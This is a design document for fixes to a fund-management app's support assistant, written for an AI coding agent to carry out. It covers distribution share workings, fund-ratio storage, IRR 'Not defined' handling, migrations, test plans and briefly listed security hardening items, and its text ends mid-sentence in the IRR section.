# Support Assistant: engine, product and security fixes (execution design)

Status: **design for Sonnet execution**. Every item below was approved on 15/12/2026, including the ones that change
existing behaviour ("The existing behaviour change is ok - go ahead"). Nothing is built yet.

Sources:

- The four area plans' gap tables: [distributions](support_assistant_plans/distributions.md),
  [fund performance](support_assistant_plans/fund_performance.md), [portfolio](support_assistant_plans/portfolio.md),
  [evergreen](support_assistant_plans/evergreen.md).
- The [security review](support_assistant_security_review.md), §3, §6 and §7.
- The [overview](support_assistant_improvements.md).
- Screen mocks: [support_assistant_fixes_mocks.html](support_assistant_fixes_mocks.html).

Every cause was re-read in the tree on 15/12/2026 (branch `support-assistant-conversations`). Where a plan was wrong,
§10 says so and the item below uses the corrected cause.

---

## 0. At a glance

| ID | Area | Change in one line | Migration | Touches an existing model or callback | Batch |
|---|---|---|---|---|---|
| D-G1 | Distributions | Store each generated payment's share working | `capital_distribution_payments.allocation_breakdown` | ⚑ `CapitalDistributionJob`, `FundUnitTransferService` | B2 |
| D-G2 | Distributions | `CapitalDistribution#share_for`; the job and an assistant preview both call it | — | ⚑ `CapitalDistribution`, `CapitalDistributionJob` | B2 (method), B9 (preview) |
| D-G3 | Distributions | Redemption skip reasons as a method that saves nothing | — | ⚑ `DefaultUnitAllocationEngine` | B2 |
| D-G5 | Distributions | No unit price for the folio's unit type → skip with a reason, not 0 units | — | ⚑ engine + `RedeemUnits` journey check | B2 |
| D-P1 | Distributions | Distribution page warning when its totals ≠ the sum of its payments | — | view only | B2 |
| FP-G1 | Fund performance | Store each ratio's working and input ids when it is computed | new table `fund_ratio_workings` | ⚑ `FundRatiosJob`, `FundRatioCalcs` | B5b |
| FP-G3 | Fund performance | An IRR with one-sign flows is stored as "Not defined" (value NULL), not 0.0 % | — | ⚑ `FundRatiosJob`, `FundRatioCalcs#xirr`, 12 consumers | B5b |
| FP-G8 | Fund performance | Public scopes the calculators sum; `ratio_review` calls them | — | ⚑ three calculators | B5a |
| FP-G10 | Fund performance | `XirrCashflow#sum` no longer calls itself; dead `invalid?` removed | — | ⚑ `XirrCashflow` | B5a |
| FP-G11 | Fund performance | MOIC and Portfolio Value to Cost read in batches; numbers identical | — | ⚑ `FundRatioCalcs`, `FundPortfolioCalcs` | B5a |
| FP-P1…P4 | Fund performance | Ratio help texts and labels; Compute Ratios warning | — | ⚑ `FundRatio::RATIO_HELP`, `help_for` | B5c |
| PF-G1/G2 | Portfolio | Store the FMV's rate and date per buy; set `valuation_id` to the price actually used | `portfolio_investments` ×3 columns | ⚑ `PortfolioComputations`, `PortfolioInvestmentCreate`, `TrackingCurrencyJob` | B4 |
| PF-G3 | Portfolio | Daily "fair value due" job + **Recompute fair value** action on a holding | — | new job, route, policy method | B4 |
| EV-G1 | Evergreen | Store each redemption's gate working at Confirm | `dealing_fills.gate_working` | ⚑ `GateAllocator`, `DealingPricer`, `DealingConfirm` | B3 |
| EV-K1 | Evergreen | An order whose KYC is no longer verified is held at Confirm (rolled when a next date exists) | — | ⚑ `DealingOrder#ready_to_deal?`, `DealingRoll.fate` | B3 |
| S-1b | Security | Restore `file_url` / `download_file_url` for documents the user may open | — | data managers, ontology | B6 |
| S-2 | Security | `show?` on every single-record data-manager lookup; scope on the two that have none | — | data managers, 4 MCP tools, `AssistantsController` | B6 |
| S-3 | Security | Narrow the code copy by exclusion; generated job + timing list | — | `SupportConsoleCodeArchive`, `SupportAssistantCodeCopy` | B7 |
| S-4 | Security | Answer filter by exact lists; outside links as text unless allow-listed | — | answer filter, rich renderer | B7 |
| S-5 | Security | Escalation summary: secret rule only; full secret list; registered progress labels | — | escalation service, provider | B7 + B8 |
| S-6 | Security | Template fix applies only in the turn after its proposal, before any lookup result in that turn | — | fix-template tool, provider | B8 |
| S-7 | Security | Shared conversations without record links: decision, no change | — | — | — |
| S-8 | Security | Production log level: closed (`production.rb:81` sets `:info`) | — | — | — |

⚑ = an existing model, column, job or callback changes. All are listed again in §9.

---

## 1. Key concepts

| Term | Meaning | Example | Stored in |
|---|---|---|---|
| **Stored working** | What CapHive saves when it works a figure out, so the figure can be explained later without being worked out again | A remittance's `allocation_breakdown` | JSON column or row |
| **Share working** (D-G1) | How one distribution payment's share was worked out: basis, exact percentage, the ICP entry used (or the fallback), and the totals it was taken from | GA-1: Commitment Percentage, 40.00000000 %, of ₹1,00,00,000 Income | `capital_distribution_payments.allocation_breakdown` |
| **ICP entry** | The latest "Investable Capital Percentage" account entry on or before the distribution date | 42 % for GA-1 on 30/11/2026 | `account_entries` |
| **Skip reason** | Why the unit engine did not redeem units for a payment | "Payment not completed" | returned, not stored |
| **Ratio working** (FP-G1) | The parts behind one stored ratio: numerator and denominator parts, formula adjustments, IRR flows by date and kind, end values, and the ids of the records in each input set | TVPI 1.45x = ₹2,90,00,000 ÷ ₹2,00,00,000, 80 remittance ids | `fund_ratio_workings` (new) |
| **One-sign flows** | Cash flows that are all money in, or all money out. No rate makes them sum to zero, so IRR is not defined | Two calls paid, no value yet | — |
| **Not defined** (FP-G3) | How such an IRR is stored: `value` NULL, `display_value` "Not defined" | XIRR on 30/06/2024 | `fund_ratios` |
| **Calculator scope** (FP-G8) | A public method returning the records a ratio sums, which the sum itself calls | `collected_remittances` | code only |
| **FMV as of / FMV rate** (PF-G1) | The date a buy's FMV was computed for, and the exchange rate row and value used | 30/11/2026, 1 USD = ₹84.50 | `portfolio_investments` |
| **Fair value due** (PF-G3) | A valuation dated today (or a rate that took effect or changed) that no recompute has applied yet | CCPS ₹2,000 dated 31/12/2026 | detected daily |
| **Gate working** (EV-G1) | How the gate filled one redemption: queue rank, pool, investor cap, ratio, what limited it | Sunita: 50 % of ₹3,60,00,000, limited by the pool | `dealing_fills.gate_working` |
| **KYC hold** (EV-K1) | An order whose KYC is no longer verified is held when it would otherwise deal: Confirm rolls it to the next date (no next date: the fund's existing rule) | Deepa Kapoor's ₹15,00,000 subscription | not stored (worked out at pricing) |
| **Firm scope vs `show?`** | The scope lists the firm's records; `show?` is the show screen's rule (folders, access rights, module flags, roles) | An RM lists a capital call but cannot open it | Pundit |
| **Exact list** (S-4) | A filter that removes only names on a list built from the code, not anything that looks like one | `AWS_S3_BUCKET` is removed, `GA_1` is kept | build manifest |
| **Replay check** | Running a new rule over saved data and listing every change it would make, before shipping | New answer filter over saved answers | read-only runner |
| **Golden dump** | Every figure a refactor could touch, written to a file before the change and compared after | All MOIC values on the dev DB | scratchpad JSON |

---

## 2. Rules for every batch

| Rule | Detail |
|---|---|
| In-flight work first (**B0**) | The fund-performance assistant build is uncommitted in this checkout: `ratio_review/`, the five tools, `fm_cs_chat_provider.rb`, `mcp_tool_registry.rb`, `mcp_record_lookup.rb`, `lookup_topics.yml`, `call_review/investor_finder.rb`, `config/application.rb`. No batch edits those files until the user has committed that build. Batches B5a, B5b, B8 and B9 wait for it. |
| Migrations | All four are in **B1**, alone. Process: write the migrations → `bin/rails db:migrate` on the dev DB (it follows this branch) → `git checkout db/schema.rb db/schema_test.rb` → hand-add only the new columns and table to `db/schema.rb` and bump its version to the newest migration → `bin/rails db:clean_schema` (rewrites `schema_test.rb`) → `git diff db/` must be additions only → `rm -rf /dev/shm/test_[1-4]` before the next Cucumber run. |
| MySQL | The repo runs MySQL 8.4. One `add_column` per statement at the end of the table is INSTANT. Do not bundle with an index (`bulk: true` + index rebuilds the table, as `20261205100000_add_entity_id_to_audits.rb` did). |
| Cucumber | Runs are **serial**: never two `pcuc` at once, `pcuc -n 4`, in the background, only the features named in the batch. Parallel batches may *write* code at the same time; all editing stops before any run (an edit mid-run mixes old and new code). |
| Dev-DB checks | Read-only `bin/rails runner` scripts in the scratchpad, wrapped in `ActiveRecord::Base.transaction { …; raise ActiveRecord::Rollback }`. Print query counts and row counts before and after. |
| Large tables | CLAUDE.md: no `blank?`/`present?` on relations, `unscope(:order)` before aggregates and `distinct`, select only needed `account_entries` columns, batch with `find_each`. |
| Code style | Comment each step inside method bodies and name the item ID (for example `# D-G5`). `rubocop -a` only on files the batch wrote. |
| Mailers | Off bounds. No mailer or mailer view changes; every fix below filters or decides before the mailer. |
| UI | Every screen change copies the named reference partial's markup. No new SCSS, theme colours only, one `ti` icon per concept. |
| Commits | None. The work stays in the tree; committing is the user's call. |

---

## 3. Distributions

```mermaid
flowchart LR
  A["Create distribution"] --> B["CapitalDistributionJob<br/>every commitment"]
  B --> C["share_for(commitment)<br/>D-G2: one method"]
  C --> D["Payment saved<br/>D-G1: allocation_breakdown"]
  D --> E["Fee lines, net, gross<br/>(unchanged)"]
  E --> F["Mark completed"]
  F --> G["Redeem Units<br/>distribution_skip_reasons<br/>D-G3"]
  G -->|"price for type > 0"| H["Fund unit saved"]
  G -->|"no price for type"| I["Skipped with reason<br/>D-G5 (was: 0 units saved)"]
  D -.-> W["Show page: totals ≠ Σ payments<br/>D-P1 warning"]
  C -.-> P["Assistant preview<br/>(B9)"]
```

Running example (from the plan): **Golden Angels Fund I**, "Distribution 2 — Nilgiri exit", 15/12/2026, Commitment
Percentage, Income ₹1,00,00,000, FVR ₹40,00,000, unit price A = ₹100. Ravi Shah GA-1 40 %, Ankit Das GA-3 35 %,
Kiran Rao GA-4 25 %.

### D-G1. Store each generated payment's share working

| | |
|---|---|
| **Cause** | `capital_distribution_job.rb:28-32` shares with the unrounded percentage, then stores `percentage: percentage.round(2)` (:46). `capital_distribution.rb:147-160` picks an ICP entry or silently falls back to the commitment percentage, and returns only the number. Nothing records the basis used, the entry, or the totals. |
| **Change** | `capital_distribution_job.rb:39-47`: write `allocation_breakdown` from D-G2's `Share`. Shape: `{"v":1, "basis", "pct_exact", "as_of", "icp_entry": {"id","reporting_date","amount_cents"} or null, "fell_back_to_commitment_pct", "of": {"income_cents","cost_of_investment_cents","reinvestment_cents"}}`. `amount_cents` is the entry's raw value (see §10, ICP scale). `fund_unit_transfer_service.rb:376-406`: set `allocation_breakdown: nil` on the duplicated payment (it is built with `dup` + `insert_all`, so it would copy the original folio's working). Import, manual create, evergreen settlement and the demo seeder leave it nil. |
| **Assistant change** | `distribution_review/amount_explanation.rb`: a `breakdown` mode when the column is present (shape as `CallReview::AmountExplanation#mode`, `BREAKDOWN_VERSION = 1`); nil keeps today's `generated` mode. `#changed_since` (:172-181) compares with the breakdown's basis, so an ICP payment is no longer compared with the commitment percentage. |
| **Migration** | `add_column :capital_distribution_payments, :allocation_breakdown, :json` — NULL, no default. **Large table** (CLAUDE.md). INSTANT (end position, no index, no FULLTEXT on the table). No backfill: the working was never recorded, so it cannot be rebuilt honestly. |
| **Old rows** | NULL. The assistant keeps today's answer: "40.00 % (percentage as stored, rounded)". |
| **Audit** | `CapitalDistributionPayment` is `Trackable.new` with no `except`, so the breakdown goes into the create audit once per payment (a few hundred bytes). Remittances do the same. Kept audited: it is small and one write per payment. |

| Who | Before | After |
|---|---|---|
| GP asks "Why does Ravi get ₹40,00,000 income?" | "40.00 % of ₹1,00,00,000 (percentage as stored, rounded)" | "40.00000000 % of ₹1,00,00,000 (Commitment Percentage on 15/12/2026)" |
| E15: seven equal folios | "14.29 % (rounded) … ₹14,28,571.43" — looks wrong | "14.28571429 % of ₹1,00,00,000 = ₹14,28,571.43", exact |
| E16: ICP basis, entry 42 % on 30/11 | "42.00 %; the entry used is not stored" | "42.00 % from the Investable Capital Percentage entry of 30/11/2026" + link; a fallback says "no ICP entry on or before 15/12/2026, so the commitment percentage was used" |
| Distribution page | — | Payment page shows a "How this share was worked out" card (mock ②), copying `capital_remittances/_allocation_card.html.erb`, rendered only when the column is present (as `capital_remittances/_show.html.erb:85`) |

| Could break | How it is avoided |
|---|---|
| A transferred payment carries the source folio's working | Explicit `nil` in `transfer_distributions` |
| The job's amounts change | They come from `share_for`, which keeps the job's exact arithmetic (D-G2 proof) |
| Old payments show an empty card | Card renders only when the column is present |

**Proof**

- Runner: create a distribution inside a rolled-back transaction on a dev fund (Commitment %), run the job inline,
  print each payment's `income_cents` and `allocation_breakdown`; `pct_exact × income / 100` rounded equals the stored
  income for every payment.
- Features: `features/funds/distributions/capital_distributions_create_and_fees.feature`,
  `capital_distribution_fixes.feature`, `distribution_payment_completion_and_fees.feature`,
  `distribution_foreign_folio.feature`, `features/funds/fund_unit.feature`,
  `features/funds/commitments/fund_unit_transfer_keeps_records.feature`,
  `features/funds/fund_import_distributions_and_documents.feature`, `features/funds/kyc_level_doc_gen.feature`,
  `features/ai/support_assistant/capital_distribution_investor_answers.feature`.
- New scenario (no feature covers a distribution on an ICP basis today): one ICP distribution with an entry for GA-1
  and none for GA-4, asserting the stored breakdown and the fallback, in `capital_distributions_create_and_fees.feature`.

### D-G2. One share method; an assistant preview calls it

| | |
|---|---|
| **Cause** | The share sum is inline in `capital_distribution_job.rb:26-33`. There is no distribution preview anywhere (`capital_distributions_controller.rb:7-244`; "Check preview" is the notice email preview). |
| **Change** | `CapitalDistribution#share_for(capital_commitment) → Share` (`Data.define(:percentage, :income_cents, :cost_of_investment_cents, :reinvestment_cents, :basis, :icp_entry, :fell_back)`), rounding exactly as the job does today. `distribution_percentage` stays as a wrapper (`share_for(cc).percentage`). The ICP read keeps today's query and order, narrowed to `select(:id, :reporting_date, :amount_cents)` (CLAUDE.md column rule; same row, same value). The job's loop calls `share_for`. |
| **Preview (B9, cheap: ~100 lines)** | `DistributionReview::Preview` + `PreviewCapitalDistributionTool` + an ontology block in `capital_distribution_review.yml` + registry + topic + guide row. Unsaved `CapitalDistribution.new(fund:, income:, cost_of_investment:, reinvestment:, distribution_on:, distribution_date:)`, `share_for` per commitment. Access: `Pundit.policy(user, CapitalDistribution.new(fund:, entity_id:)).create?`, refused as "Fund N not found or no access". Basis Upload refused. `missing_rates`: one `FxRateResolver.lookup` per distinct folio currency, inside a rolled-back transaction (the resolver may write a derived row), because `share_for` does no FX (§10). Query budget: ≤ 25 + one ICP read per commitment on an ICP basis. |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| Meera asks "If we distribute ₹1 Cr by commitment?" | "I can't preview a distribution" | 3 investors: Ravi ₹40,00,000 (40 %), Ankit ₹35,00,000, Kiran ₹25,00,000; "fee lines (TDS) are worked out when the payments are created"; nothing saved |

| Could break | How it is avoided |
|---|---|
| Job amounts drift by a paisa | `share_for` is the job's own arithmetic moved, not rewritten; golden dump below |
| ICP tie on one reporting date picks another entry | The query and its order are unchanged |

**Proof**

- Golden dump: before the change, a runner computes `distribution_percentage` and the three products for every
  commitment of 10 dev distributions (both bases) and writes them to the scratchpad; after, `share_for` must return
  identical values.
- Features: as D-G1, plus `features/ai/support_assistant/capital_call_preview.feature` as the model for the new
  `capital_distribution_preview.feature` (H12, E40, E41, X6, X7 of the plan) in B9.

### D-G3. Redemption skip reasons without writing

| | |
|---|---|
| **Cause** | `default_unit_allocation_engine.rb:117-165`: the reasons are inline at :155-163, and the method saves a `FundUnit` when the conditions pass, so nothing can ask "why not?" without writing. |
| **Change** | Public `distribution_skip_reasons(cdp) → [String]` (empty when it would redeem), same messages as today: "Payment not completed", "No payment amount", "No unit prices in distribution", "No unit type in commitment", "Fund units already redeemed", plus D-G5's new one. `allocate_distribution_payment` calls it. The header line ("Skipping fund units generation for …") is added only by the caller. Use `exists?`, not `present?`, on `fund_units` (the remittance twin at :77-88 uses `present?`; fix it in the same edit). `DistributionReview::MissingUnits#reasons` (`missing_units.rb:79-98`) calls the method; keep its own "The fund has no unit types" (the engine has no message for it). |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| "Why weren't Ravi's units redeemed?" | The assistant re-states its own copy of the reasons | The engine's own reasons, so the answer cannot drift from the engine |

**Proof:** runner on 20 completed dev payments without units: the reasons list is the same as the assistant printed
before. Features: `features/ai/support_assistant/capital_distribution_units.feature`, `features/funds/fund_unit.feature`,
`features/funds/distributions/capital_distribution_journey.feature`, `features/api/calls_distributions_bulk.feature`,
`features/funds/evergreen/settlement.feature`, `features/funds/fund_units_delete_guard.feature`.

### D-G5. No unit price for the folio's unit type → skip with a reason

| | |
|---|---|
| **Cause** | `default_unit_allocation_engine.rb:137` `unit_prices[unit_type].to_d * 100` gives 0 for a missing type; :140 gives quantity 0; :152 saves the 0-unit `FundUnit`. `redeem_units.rb:20-24` and `step_investors.rb:73-76` count any fund unit, so the journey step passes. The 0-unit row also blocks a later fix: :133 skips a payment that already has a unit, so adding the price and pressing Redeem Units again does nothing. |
| **Change** | Guard: require `unit_prices[unit_type].to_d.positive?`; reason "Invalid unit price in distribution, for unit type" (the remittance wording, :85). **Journey check** (`workflow_checks/capital_distribution/redeem_units.rb:20-21`) and `DistributionReview::StepInvestors#without_units` (`step_investors.rb:73-74`): a completed payment whose unit type has no positive price is counted as **waiting**, with the message "N payments have no unit price for their unit type — edit the distribution's unit prices, then press Redeem Units". Without this the step shows "N-1 of N redeemed" with a button that cannot fix it. |
| **Old 0-unit rows** | Not changed. They still block re-redeem (:133). The assistant's E37 sentence stays for them. Deleting them is a support task (dry-run first), not part of this change. A read-only count of `FundUnit.where(owner_type: "CapitalDistributionPayment", quantity: 0)` is printed by the B2 runner so the user knows how many exist. |
| **Migration** | None |
| **Emails** | `cleanup` (:189-195) already emails skip errors through the existing mailer; no mailer change. |

| Who | Before | After |
|---|---|---|
| E37: prices {A: ₹100}, GA-1 is unit type B, completed, Redeem Units pressed | A 0-unit row saved; step "Redeem units" done; LP's units unchanged | No row; step waits with "1 payment has no unit price for its unit type"; the assistant says "the distribution has no price for unit type B" from the engine's reason |

| Could break | How it is avoided |
|---|---|
| Journeys stuck at Redeem units | The check names the cause and the fix |
| `capital_distribution_units.feature` "Zero units" (E37) asserts the old sentence | Rewrite that scenario's expectation to the reasons path (`missing_units.rb:94`) |
| `BlocksDestroyWithFundUnits` no longer blocks deleting such payments | Intended: there is no unit to protect |

**Proof:** runner (rolled back) on a dev distribution with a missing type: no `FundUnit` created, reason returned.
Features: as D-G3, plus `features/funds/distributions/capital_distribution_journey_ui.feature`.

### D-P1. Distribution page warning when its totals ≠ the sum of its payments

| | |
|---|---|
| **Cause** | Nothing re-shares payments when Income, FVR or Reinvestment is edited (no callback). Only net, gross and completed net roll up (`capital_distribution_payment.rb:106-121`); the three shared totals do not. |
| **Change** | Move `DistributionReview::Diagnosis#payments_total` (`diagnosis.rb:219-229`) and `#totals_drift` (:192-204) into one shared method, `CapitalDistribution#payment_totals_drift` (one `pick(COUNT, SUM×3)` with `unscope(:order)` on the `capital_distribution_id` index; tolerance 1 cent per payment, as :199). Diagnosis calls it. Skip legacy distributions whose own totals are 0 (`AmountExplanation#legacy?`, :72-75) and Upload-basis distributions with no payments yet. New partial `capital_distributions/_totals_warning.html.erb`, rendered in `show.html.erb` **between :8 and :9** (the details card at :9 is `state: "closed"`, so a warning inside it would be hidden). |
| **Markup reference** | `capital_calls/_allocation_tab.html.erb:42` (`alert alert-warning py-2`) with `ti ti-alert-triangle` as in `funds/_lp_portfolio_picks_notice.html.erb`. Mock ①. |
| **Migration** | None. One SUM query per page view. |

| Who | Before | After |
|---|---|---|
| E7: Income edited ₹1 Cr → ₹1.2 Cr after payments | Page shows Income ₹1,20,00,000; nothing says the payments total ₹1,00,00,000 | Warning: "Payments total ₹1,00,00,000.00 of Income, but the distribution's Income is ₹1,20,00,000.00 (difference ₹20,00,000.00). Payments are not worked out again when the distribution is edited. Edit the payments, or upload them again." |

| Could break | How it is avoided |
|---|---|
| Historic distributions alarm users (dev: 31 of 265 drift, mostly legacy) | Legacy rule excludes zero-total distributions; the warning states the facts only |
| Page query count | One indexed `pick` |

**Proof:** runner prints the drift for every dev distribution (count only) and for E7's example. Features:
`features/funds/distributions/capital_distributions_create_and_fees.feature`, `capital_distribution_journey_ui.feature`,
`capital_distribution_fixes.feature`, `distribution_fee_copy_to_all.feature`, `distribution_foreign_folio.feature`,
`features/ai/support_assistant/capital_distribution_diagnosis.feature` (E7).

**Effect on the distributions plan:** G1 replaces "as stored, rounded" with exact working for new payments; G3 removes
the copied reasons; the Phase 2 preview (plan task 12) becomes B9.

---

## 4. Fund performance

```mermaid
flowchart TD
  subgraph Calc["Calculators (FP-G8: public scopes)"]
    S1["collected_remittances"] --> PI["paid in"]
    S2["completed_distribution_payments"] --> DI["distributions"]
    S3["value_entry(name)"] --> V["value"]
    S4["irr_remittance_payments<br/>irr_distribution_payments"] --> CF["XirrCashflow<br/>FP-G10: sum fixed"]
    M["moic_components<br/>FP-G11: batched reads"]
  end
  CF --> SG{"one-sign flows?<br/>FP-G3"}
  SG -- yes --> ND["value NULL<br/>'Not defined'"]
  SG -- no --> X["xirr_py → rate"]
  PI & DI & V & X & M --> J["FundRatiosJob<br/>FundRatio row"]
  J --> W["fund_ratio_workings<br/>FP-G1/G9: parts + input ids"]
  W --> RR["ratio_review reads working<br/>(rebuild only to check freshness)"]
  S1 & S2 & S3 -.-> RR
```

Running example (from the plan): **Golden Angels Fund I** on 31/12/2025. Paid in ₹2,00,00,000; distributions
₹50,00,000; FMV ₹2,20,00,000 + Cash In Hand ₹20,00,000. DPI 0.25x, RVPI 1.2x, TVPI 1.45x, IRR 25.63 %. Ravi (GA-1):
DPI 0.23x (net), TVPI 1.43x, IRR 31.13 %.

### FP-G1 / G9. Store each ratio's working and its input ids

| | |
|---|---|
| **Cause** | `FundRatiosJob` writes name, value and display value only (`fund_ratios_job.rb:113-191`). The cash flows are built every time (`fund_ratio_calcs.rb:22-97`) and thrown away unless Return Cash Flows is ticked (then only as a CSV `Document`). Multiples keep memoised sums only; formula adjustments are lost inside `apply_static_formulas` (:283-309). `fund_ratios.cash_flows` (json) has had no reader since `2f87ea112f` (May 2024); trackable was removed from `FundRatio` the same afternoon and re-enabled in `509802ba13` (24/07/2026). |
| **Decision: where** | **New table `fund_ratio_workings`**, not `fund_ratios.cash_flows` and not a new column. Why: `FundRatio` is `Trackable.new` on **all columns**, so a working column would copy tens of KB into `audits` (already 2.1 GB) on every run; and every `SELECT fund_ratios.*` (headline cards, lists, exports, MCP, the validation-rule context provider on each create) would load it. Not chosen: reusing `cash_flows` (legacy rows hold double-encoded strings; same audit and `SELECT *` cost). |
| **Shape** | `{"v":1, "kind": "multiple" \| "irr" \| "moic" \| "ratio", "parts": {"numerator": [{"part","cents"}], "denominator": [...]}, "formula_adjustments": [{"ratio_formula_id","name","applies_to","cents","entry_ids"}], "flows": [{"date","kind","cents","count"}], "end_values": {"fmv_cents","cash_in_hand_cents","nca_cents"}, "inputs": {"remittance_payment_ids","remittance_ids","distribution_payment_ids","value_entry_ids","holding_ids"}, "inputs_fingerprint"}`. Flows are summed by (date, kind), exactly as `flow_summary.rb` groups them. Id arrays above 20,000 are dropped for that set with `"ids_truncated": true` (the fingerprint still covers them). |
| **Change** | `fund_ratio_calcs.rb`: an optional recorder argument to `apply_static_formulas` and `apply_formula_cashflows` that collects each formula's entries; `moic_components` returns its pre-formula totals. `fund_ratios_job.rb`: after each owner's ratios are created, one `insert_all` of their workings; before the existing `delete_all` (:102), delete the workings of those ratios (the delete is a hard `delete_all` with no callbacks). `FundRatio has_one :working, class_name: "FundRatioWorking", dependent: :delete` for every other destroy path. `XirrTransaction`: if a source id is added for G9, override `as_json` so `XirrApi` (`xirr_api.rb:20`, `cash_flows.to_json`) does not post it to xirr_py. |
| **Migration** | `create_table :fund_ratio_workings` — `fund_ratio_id` bigint NOT NULL, unique index; `working` json NOT NULL; `inputs_fingerprint` string(64); `version` smallint NOT NULL default 1; timestamps; `add_foreign_key :fund_ratio_workings, :fund_ratios, on_delete: :cascade`. New table, so no INSTANT question. Not Trackable. |
| **Old rows** | No working. `explain_fund_ratio` keeps the rebuild-and-match path (`mode: rebuilt_matches / rebuilt_differs`). |
| **Assistant change** | `ratio_review/ratio_explanation.rb` and `input_set.rb` read the working when present (`mode: "stored"`), rebuild only to check freshness, and list an out-of-date figure's **own** inputs from the stored ids (G9) instead of today's records. |

| Who | Before | After |
|---|---|---|
| "Which cash flows went into the 25.63 % IRR?" after a remittance was edited since | "These are today's records; the stored figure was computed from an earlier set" | The five flows stored with the ratio, plus "1 remittance changed since 05/01/2026" with its link |
| "Prove TVPI 1.45x" | Rebuilt now (~37 queries) | Read from the stored working (1 query); rebuild only to say whether it is still current |

| Could break | How it is avoided |
|---|---|
| Ratio job time (also inside allocation runs, `run_formulas.rb:543`) | One `insert_all` per owner; flows are already built. Measure on the dev Demo Fund before and after (budget: ≤ 10 % slower) |
| `XirrCashflow#<<` re-sorts on every append (O(n² log n)) | Not changed here (behaviour-neutral fix noted in §10); the working reads the finished list once |
| Orphan workings | Explicit delete in the job + FK cascade + `dependent: :delete` |
| SQLite tests do not enforce the FK | The job's explicit delete is the guarantee; the FK is for MySQL |

**Proof:** runner (rolled back) runs `FundRatiosJob.perform_now` for the Demo Fund (Master) 31/03/2026: every ratio
row has one working; the working's parts reproduce the stored value (multiples to 0.0005, IRR at 2 dp via the stored
flows); stored values identical to the run before the change. Features: `features/funds/ledger/fund_ratio.feature`,
`ratio_formula.feature`, `change_tracking_currency.feature`, `fund_ratio_run.feature`, `fund_ratio_run_template.feature`,
`features/funds/commitments/capital_commitment_concurrent_updates.feature`,
`features/ai/support_assistant/fund_performance_{explain,inputs,compare,missing}.feature` (need xirr_py on :8000).

### FP-G3. IRR with one-sign flows stored as "Not defined"

| | |
|---|---|
| **Cause** | xirr_py answers one-sign flows with `{"xirr":0}`; `fund_ratio_calcs.rb:100` `… \|\| 0` also turns a nil answer into 0; the job writes `display_value: "#{xirr} %"` (`fund_ratios_job.rb:120,128`). Removing `\|\| 0` alone does not fix it (§10). |
| **Change** | `FundRatioCalcs#xirr(..., not_defined_as_nil: false)`: when true, return nil if the flows have no inflow or no outflow (the `FundScenarioXirr` pattern, `fund_scenario_xirr.rb:11-12`), before calling the service. Only `FundRatiosJob` passes `true` (:118, :125), so scenarios, portfolio-company IRR, holding IRR and multi-fund runs keep today's behaviour (opt-in; see §10 for their own 0 / crash cases). The job stores `value: nil, display_value: "Not defined"`. |
| **How it is stored** | `fund_ratios.value` NULL (the column is already nullable; an explicit nil overrides the 0.0 default) and `display_value` "Not defined" (≤ 50 chars). Not chosen: keeping 0 with a flag (0 % would still reach charts, tones and templates); writing no row (SOA/KYC `(name, MAX(end_date))` subqueries would silently show the **previous** quarter's IRR). |
| **Migration** | None |
| **Old rows** | Keep "0.0 %" until the next Compute Ratios for that date. |

**Every consumer of `FundRatio#value`, and what each does with NULL** (each fixed or confirmed in B5b):

| Consumer | file:line | With NULL today | Change |
|---|---|---|---|
| Aggregate widget value | `_fund_ratio_aggregate.html.erb:261` (`"%.Nf" % fr.value`) | **Crash** (TypeError) | Use `display_value` first, as :364 does |
| Aggregate widget charts | `_fund_ratio_aggregate.html.erb:108,128,136`; `_company_ratios_aggregate.html.erb:28,31` (`.to_f.round`) | Plotted as 0 | Skip nil points |
| Portfolio report generators | `portfolio_report_doc_generator.rb:263-264,274-275`; `portfolio_report_consolidated_doc_generator.rb:281-282,310-311` (`latest[k] \|\|= value`) | **Silently stale**: an older quarter's value replaces the nil | `latest[k] = value unless latest.key?(k)`; nil → "Not defined" |
| Fund card tone | `funds_helper.rb:310` (`value.to_f`) | Red "poor" | nil → neutral |
| Investor ratio list | `investors/_fund_ratio_list.html.erb:28` | " %" | Use `display_value` |
| Portfolio helper | `portfolio_helper.rb:163-164` (`&.value \|\| 0`) | 0 (as today) | nil stays nil; caller shows "Not defined" |
| SOA / KYC doc generators | `soa_generator.rb:404,421`; `kyc_doc_generator.rb:290,306` (`value.to_d`) | "-" via `format_`, "0.0" bare | Pass nil through; bare reference renders blank |
| SOA / KYC raw | `soa_generator.rb:287`; `kyc_doc_generator.rb:412` | Blank | No change |
| Charts | `portfolio_helper.rb:39,57,189`; `fund_dashboard_helper.rb:37,268` (`&.round`) | Gap in the line | No change |
| Scenario screens | `simple_scenario_helper.rb:20`, `simple_scenario.html.erb:76` | Blank or gap | No change |
| Ratio show, xlsx export, fund export | `fund_ratios/show.html.erb:76`; `index.xlsx.axlsx:12`; `fund_xl_export.rb:22` | Blank | Write `display_value` when value is nil; a re-import of "Not defined" maps to nil in `ImportFundRatio#parse_value` (`import_fund_ratio.rb:121`), not 0 |
| JSON API / mobile | `_fund_ratio.json.jbuilder:1`; `mobile/src/api/types.ts:77` (`number \| null`) | null, mobile shows display_value | No change |
| Headline cards, pivot, scenarios grid, cards | display_value readers; `_index_scenarios.html.erb:97` (`link_to(display_value)`) | "Not defined" | Guard `link_to(nil)` |
| Assistants / LP query / MCP | `fund_assistant_data_manager.rb:760`; `portfolio_assistant_data_manager.rb:417`; `lp_query_scope.rb:71`; `ontology/fund_ratio.yml:26-32` | null; NULLs sort first | Ontology description says "null = not defined"; run the drift guard |
| Validation-rule context | `fund_ratio_rule_context_provider.rb:13` | Fine | No change |
| Assistant rebuild | `ratio_review/ratio_rebuild.rb:227,230` | **Wrong**: stored nil read as "no row"; nil rebuild becomes 0 | Distinguish "no row" from "not defined" |
| Assistant missing / change | `ratio_review/missing_ratio.rb:259-276`; `ratio_change.rb:207-210` | Keyed on 0 | Key on nil (and 0 for old rows) |

| Who | Before | After |
|---|---|---|
| Plan E3: fund on 30/06/2024, two calls paid, nothing valued yet | Ratios tab: XIRR **0.0 %**; fund card red | XIRR **Not defined** (tooltip: "Every cash flow so far is money paid in. IRR needs money coming back or a value."); card neutral |
| Portfolio report for that quarter | Silently shows the previous quarter's IRR when it was nil | "Not defined" |

| Could break | How it is avoided |
|---|---|
| The crash at `_fund_ratio_aggregate.html.erb:261` | Fixed in the same batch |
| Scenario and portfolio IRR paths | Opt-in keyword; they are not changed |
| `fund_performance_missing.feature:57-70` expects "0.0 % here means not defined" | Updated with `missing_ratio.rb` in the same batch |

**Proof:** runner (rolled back): a fund with one-sign flows stores NULL + "Not defined"; render each consumer above
